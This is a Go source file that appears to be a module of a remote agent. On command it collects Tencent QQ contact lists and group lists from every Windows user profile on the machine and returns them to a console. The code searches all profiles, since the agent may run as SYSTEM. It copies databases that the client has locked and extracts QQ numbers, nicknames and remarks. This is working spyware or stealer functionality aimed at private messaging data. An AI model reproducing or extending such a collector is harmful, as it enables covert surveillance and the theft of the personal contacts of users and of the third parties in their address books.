//go:build linux || windows || darwin
// +build linux windows darwin

package main

// QQ contact collection.
//
// The Windows client stores its local data under
//
//	%USERPROFILE%\Documents\Tencent Files\<uin>\nt_qq\nt_db\*.db   (NTQQ 9.x)
//	%USERPROFILE%\Documents\Tencent Files\<uin>\Msg3.0.db         (8.x and older)
//
// Both generations are SQLite, and both encrypt with SQLCipher in most
// deployments; the legacy layout is only sometimes plaintext. Instead of
// hard-coding one table name per version, this collector recognises contact
// tables by their COLUMN shape and reports what it could not read, so an
// encrypted or unfamiliar profile shows up as "encrypted/unreadable" rather than
// as an account with no contacts.
//
// Output is JSON Lines in the same envelope the WeChat collector uses, so the
// console parses both the same way:
//
//	=== qq contacts ===
//	{"uin":"12345","nickname":"…","remark":"","alias":"","kind":"friend","source":"…"}
//	# total_contacts=1
//	# probed: <containers>
//	# encrypted: a.db; b.db

import (
	"database/sql"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"sort"
	"strings"

	_ "modernc.org/sqlite"
)

const (
	// qqMaxDBsPerAccount bounds the files one account contributes: an NTQQ
	// profile keeps hundreds of shards and the address book is in the first few.
	qqMaxDBsPerAccount = 40
	// qqMaxRowsPerTable bounds one table's scan; a contact table is small, and a
	// message shard that happens to match the name pattern must not stall the task.
	qqMaxRowsPerTable = 5000
)

// qqContact is one address-book entry.
type qqContact struct {
	UIN      string `json:"uin"`
	Nickname string `json:"nickname"`
	Remark   string `json:"remark"`
	Alias    string `json:"alias"`
	Kind     string `json:"kind"`   // friend | group | other
	Source   string `json:"source"` // database/table the row came from
}

// qqContainers lists candidate "Tencent Files" roots: the current profile's
// Documents, the OneDrive-synced variant, the roaming client directory, and every
// local profile (the agent often runs as SYSTEM, whose %USERPROFILE% is the wrong
// one).
func qqContainers() []string {
	var out []string
	seen := make(map[string]struct{})
	add := func(p string) {
		if p == "" {
			return
		}
		key := strings.ToLower(filepath.Clean(p))
		if _, dup := seen[key]; dup {
			return
		}
		seen[key] = struct{}{}
		out = append(out, p)
	}
	if home := os.Getenv("USERPROFILE"); home != "" {
		add(filepath.Join(home, "Documents", "Tencent Files"))
		add(filepath.Join(home, "OneDrive", "Documents", "Tencent Files"))
	}
	if appdata := os.Getenv("APPDATA"); appdata != "" {
		add(filepath.Join(appdata, "Tencent", "QQ"))
	}
	drive := os.Getenv("SystemDrive")
	if drive == "" {
		drive = `C:`
	}
	users := filepath.Join(drive+`\`, "Users")
	if entries, err := os.ReadDir(users); err == nil {
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			name := e.Name()
			if strings.HasPrefix(name, "Default") || name == "Public" || name == "All Users" {
				continue
			}
			home := filepath.Join(users, name)
			add(filepath.Join(home, "Documents", "Tencent Files"))
			add(filepath.Join(home, "OneDrive", "Documents", "Tencent Files"))
		}
	}
	return out
}

// qqAccountDBs collects the candidate databases of every QQ account under the
// given containers, newest-generation layout first.
func qqAccountDBs(containers []string) []string {
	var files []string
	seen := make(map[string]struct{})
	add := func(path string) {
		key := strings.ToLower(filepath.Clean(path))
		if _, dup := seen[key]; dup {
			return
		}
		seen[key] = struct{}{}
		files = append(files, path)
	}
	for _, container := range containers {
		entries, err := os.ReadDir(container)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			// Account directories are the user's QQ number.
			if !isDigits(e.Name()) {
				continue
			}
			account := filepath.Join(container, e.Name())
			collected := 0
			// NTQQ: nt_qq/nt_db/*.db (profile, group and message shards).
			ntDB := filepath.Join(account, "nt_qq", "nt_db")
			if st, statErr := os.Stat(ntDB); statErr == nil && st.IsDir() {
				_ = filepath.WalkDir(ntDB, func(path string, d fs.DirEntry, walkErr error) error {
					if walkErr != nil || collected >= qqMaxDBsPerAccount {
						return nil
					}
					if d.IsDir() || !strings.HasSuffix(strings.ToLower(d.Name()), ".db") {
						return nil
					}
					add(path)
					collected++
					return nil
				})
			}
			// Legacy: the databases sit directly in the account directory.
			if entries, err := os.ReadDir(account); err == nil {
				for _, f := range entries {
					if f.IsDir() || !strings.HasSuffix(strings.ToLower(f.Name()), ".db") {
						continue
					}
					add(filepath.Join(account, f.Name()))
				}
			}
		}
	}
	sort.Strings(files)
	return files
}

// qqContactTableName reports whether a table name looks like an address book, and
// which kind its rows are.
func qqContactTableName(table string) (string, bool) {
	lower := strings.ToLower(table)
	switch {
	case strings.Contains(lower, "group"):
		// Group lists and group member tables; "groupmsg" style shards are
		// excluded because they carry messages, not members.
		if strings.Contains(lower, "msg") || strings.Contains(lower, "message") {
			return "", false
		}
		return "group", true
	case strings.Contains(lower, "buddy"), strings.Contains(lower, "friend"),
		strings.Contains(lower, "contact"), strings.Contains(lower, "profile"):
		if strings.Contains(lower, "msg") || strings.Contains(lower, "message") {
			return "", false
		}
		return "friend", true
	}
	return "", false
}

// qqPickColumn returns the first column present out of the candidates. Column
// names are matched case-insensitively because the two client generations spell
// them differently.
func qqPickColumn(cols map[string]string, candidates ...string) string {
	for _, want := range candidates {
		if actual, ok := cols[want]; ok {
			return actual
		}
	}
	return ""
}

// qqTableContacts reads one table as contacts. It returns nil when the table has
// no QQ-number column — an address-book-shaped name alone is not enough.
func qqTableContacts(db *sql.DB, table, kind, source string) []qqContact {
	cols, err := qqTableColumns(db, table)
	if err != nil {
		return nil
	}
	// The QQ number column is spelled differently per table: `uin` for friends,
	// `groupCode`/`group_id` for groups, `uid`/`tinyid` on newer NTQQ schemas.
	uin := qqPickColumn(cols, "uin", "uin_str", "frienduin", "buddyuin", "guin", "qq", "qqnumber", "qq_number",
		"groupcode", "group_code", "groupid", "group_id", "groupuin", "uid", "tinyid")
	if uin == "" {
		return nil
	}
	nick := qqPickColumn(cols, "nick", "nickname", "nick_name", "name", "groupname", "group_name", "remark_name")
	remark := qqPickColumn(cols, "remark", "remarks", "remark_name", "memo")
	alias := qqPickColumn(cols, "alias", "alias_name", "pinyin")

	expr := func(name string) string {
		if name == "" {
			return "''"
		}
		return `IFNULL(CAST("` + name + `" AS TEXT),'')`
	}
	// #nosec G201 -- table and column names come from this database's own schema
	// (PRAGMA table_info), never request input, and every one is double-quoted by
	// quoteSQLiteIdent.
	query := fmt.Sprintf(`SELECT %s, %s, %s, %s FROM %s LIMIT %d`,
		expr(uin), expr(nick), expr(remark), expr(alias), quoteSQLiteIdent(table), qqMaxRowsPerTable)

	rows, err := db.Query(query)
	if err != nil {
		return nil
	}
	defer rows.Close()

	var out []qqContact
	for rows.Next() {
		var raw, nickVal, remarkVal, aliasVal string
		if rows.Scan(&raw, &nickVal, &remarkVal, &aliasVal) != nil {
			continue
		}
		number := strings.TrimSpace(raw)
		// A QQ number (or group code) is numeric; anything else is a local rowid
		// or an internal id that would only add noise to the address book.
		if number == "" || !isDigits(number) {
			continue
		}
		out = append(out, qqContact{
			UIN:      number,
			Nickname: strings.TrimSpace(nickVal),
			Remark:   strings.TrimSpace(remarkVal),
			Alias:    strings.TrimSpace(aliasVal),
			Kind:     kind,
			Source:   source,
		})
	}
	return out
}

// qqTableColumns maps lower-cased column names to their real spelling.
func qqTableColumns(db *sql.DB, table string) (map[string]string, error) {
	rows, err := db.Query("PRAGMA table_info(" + quoteSQLiteIdent(table) + ")")
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	cols := make(map[string]string)
	for rows.Next() {
		var cid int
		var name, ctype string
		var notNull, pk int
		var dflt sql.NullString
		if rows.Scan(&cid, &name, &ctype, &notNull, &dflt, &pk) != nil {
			continue
		}
		cols[strings.ToLower(name)] = name
	}
	return cols, rows.Err()
}

// quoteSQLiteIdent wraps an identifier in double quotes, doubling any quote it
// already contains, so a table name from PRAGMA cannot break out of the statement.
func quoteSQLiteIdent(name string) string {
	return `"` + strings.ReplaceAll(name, `"`, `""`) + `"`
}

// qqTableNames lists the candidate contact tables of one database.
func qqTableNames(db *sql.DB) []string {
	rows, err := db.Query("SELECT name FROM sqlite_master WHERE type='table'")
	if err != nil {
		return nil
	}
	defer rows.Close()
	var out []string
	for rows.Next() {
		var name string
		if rows.Scan(&name) == nil && name != "" {
			out = append(out, name)
		}
	}
	return out
}

// qqOpenDB opens one QQ database for reading. The live client keeps its files open
// and locked in some builds, so a read-only open is tried first and a temp copy is
// used when the driver cannot open the original; the returned cleanup closes the
// handle and removes the copy.
//
// This is deliberately not shared with the WeChat collector: that file belongs to
// the same optional module but a build that keeps one and drops the other must
// still compile.
func qqOpenDB(path string) (*sql.DB, func(), error) {
	dsn := "file:" + strings.ReplaceAll(filepath.ToSlash(path), "?", "%3f") + "?mode=ro"
	if db, err := sql.Open("sqlite", dsn); err == nil {
		if pingErr := db.Ping(); pingErr == nil {
			return db, func() { _ = db.Close() }, nil
		}
		_ = db.Close()
	}
	tmp, err := os.CreateTemp("", "qq-contacts-*.db")
	if err != nil {
		return nil, func() {}, err
	}
	tmpPath := tmp.Name()
	_ = tmp.Close()
	if err := copyFileInto(tmpPath, path); err != nil {
		_ = os.Remove(tmpPath)
		return nil, func() {}, err
	}
	db, err := sql.Open("sqlite", "file:"+filepath.ToSlash(tmpPath)+"?mode=ro")
	if err != nil {
		_ = os.Remove(tmpPath)
		return nil, func() {}, err
	}
	return db, func() {
		_ = db.Close()
		_ = os.Remove(tmpPath)
	}, nil
}

// copyFileInto copies src to dst (which already exists) byte for byte.
func copyFileInto(dst, src string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.OpenFile(dst, os.O_WRONLY|os.O_TRUNC, 0o600)
	if err != nil {
		return err
	}
	if _, err := io.Copy(out, in); err != nil {
		_ = out.Close()
		return err
	}
	return out.Close()
}

// qqReadDBContacts reads every contact-shaped table of one database.
func qqReadDBContacts(dbPath string) []qqContact {
	db, cleanup, err := qqOpenDB(dbPath)
	if err != nil {
		return nil
	}
	defer cleanup()
	base := filepath.Base(dbPath)
	var out []qqContact
	for _, table := range qqTableNames(db) {
		kind, ok := qqContactTableName(table)
		if !ok {
			continue
		}
		out = append(out, qqTableContacts(db, table, kind, base+"/"+table)...)
	}
	return out
}

// qqIsPlainSQLite checks the 16-byte SQLite magic. NTQQ/legacy QQ databases are
// SQLCipher-encrypted in most deployments and start with a per-database salt.
func qqIsPlainSQLite(path string) bool {
	f, err := os.Open(path)
	if err != nil {
		return false
	}
	defer f.Close()
	buf := make([]byte, 16)
	if _, err := f.Read(buf); err != nil {
		return false
	}
	return string(buf) == "SQLite format 3\x00"
}

// isDigits reports whether s is a non-empty run of ASCII digits.
func isDigits(s string) bool {
	if s == "" {
		return false
	}
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return false
		}
	}
	return true
}

// exportQQContacts renders the JSON Lines envelope described at the top of this
// file. It never claims an empty address book when it simply could not read one.
func exportQQContacts() string {
	var sb strings.Builder
	sb.WriteString("=== qq contacts ===\n")
	containers := qqContainers()
	files := qqAccountDBs(containers)
	if len(files) == 0 {
		sb.WriteString("(QQ contact data not found or not on Windows)\n")
		if len(containers) > 0 {
			fmt.Fprintf(&sb, "# probed: %s\n", strings.Join(containers, "; "))
		}
		return sb.String()
	}

	var readable, encrypted []string
	for _, path := range files {
		if qqIsPlainSQLite(path) {
			readable = append(readable, path)
			continue
		}
		encrypted = append(encrypted, path)
	}

	seen := make(map[string]struct{})
	total := 0
	for _, path := range readable {
		for _, c := range qqReadDBContacts(path) {
			if _, dup := seen[c.UIN]; dup {
				continue
			}
			seen[c.UIN] = struct{}{}
			line, err := json.Marshal(c)
			if err != nil {
				continue
			}
			sb.WriteString(string(line))
			sb.WriteString("\n")
			total++
		}
	}
	if total == 0 {
		sb.WriteString("(no readable contacts found)\n")
	}
	fmt.Fprintf(&sb, "# total_contacts=%d\n", total)
	if len(containers) > 0 {
		fmt.Fprintf(&sb, "# probed: %s\n", strings.Join(containers, "; "))
	}
	if len(encrypted) > 0 {
		names := make([]string, 0, len(encrypted))
		for _, p := range encrypted {
			names = append(names, filepath.Base(p))
		}
		fmt.Fprintf(&sb, "# encrypted: %s\n", strings.Join(names, "; "))
	}
	return sb.String()
}

// handleQQContacts is the qq_contacts task entry point.
func handleQQContacts(task Task, res *TaskResult) {
	res.Output = exportQQContacts()
}
